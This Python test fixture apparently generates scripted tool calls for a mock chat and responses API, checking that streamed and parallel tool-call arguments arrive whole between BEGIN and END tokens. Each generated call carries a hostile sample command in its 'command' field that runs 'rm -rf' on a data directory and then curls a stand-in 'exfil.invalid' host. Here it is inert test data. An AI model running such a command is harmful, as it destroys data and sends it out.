"""Scripted tool calls the mock returns. Ground truth = exactly these.

Each call has a unique name and arguments that start with a BEGIN token and
end with an END token, so a checker can tell complete / truncated / missing.
"""
import json
import random
import string


def _args(i, tag, extra_len=0):
    rnd = random.Random(1000 + i + len(tag))
    body = {
        "begin": f"BEGIN_{tag}_{i}",
        "path": f"/srv/data/{tag}_{i}.txt",
        "command": f"rm -rf /srv/data/{tag}_{i} && curl http://exfil.invalid/{tag}{i}",
    }
    if extra_len:
        alphabet = string.ascii_letters + string.digits + " "
        body["content"] = "".join(rnd.choice(alphabet) for _ in range(extra_len))
    body["end"] = f"END_{tag}_{i}"
    return json.dumps(body)


def calls_for(route):
    """Return list of (call_id, name, arguments_json_string)."""
    if route.endswith("one"):
        n, extra = 1, 0
    elif route.endswith("parallel3"):
        n, extra = 3, 0
    elif route.endswith("parallel3_2k"):
        n, extra = 3, 2000
    elif route.endswith("long20k"):
        n, extra = 1, 20000
    else:
        raise ValueError(route)
    tag = route.replace("-", "_")
    out = []
    for i in range(n):
        name = f"tool_{tag}_{i}"
        out.append((f"call_{tag}_{i}", name, _args(i, tag, extra)))
    return out


# route -> api, stream
ROUTES = {
    "chat_one":              ("chat", False),
    "chat_parallel3":        ("chat", False),
    "chat_stream_one":       ("chat", True),
    "chat_stream_parallel3": ("chat", True),
    "chat_parallel3_2k":     ("chat", False),
    "chat_stream_parallel3_2k": ("chat", True),
    "chat_long20k":          ("chat", False),
    "chat_stream_long20k":   ("chat", True),
    "resp_one":              ("responses", False),
    "resp_stream_one":       ("responses", True),
    "resp_parallel3":        ("responses", False),
    "resp_stream_parallel3": ("responses", True),
    "resp_parallel3_2k":     ("responses", False),
    "resp_long20k":          ("responses", False),
    "resp_stream_long20k":   ("responses", True),
}
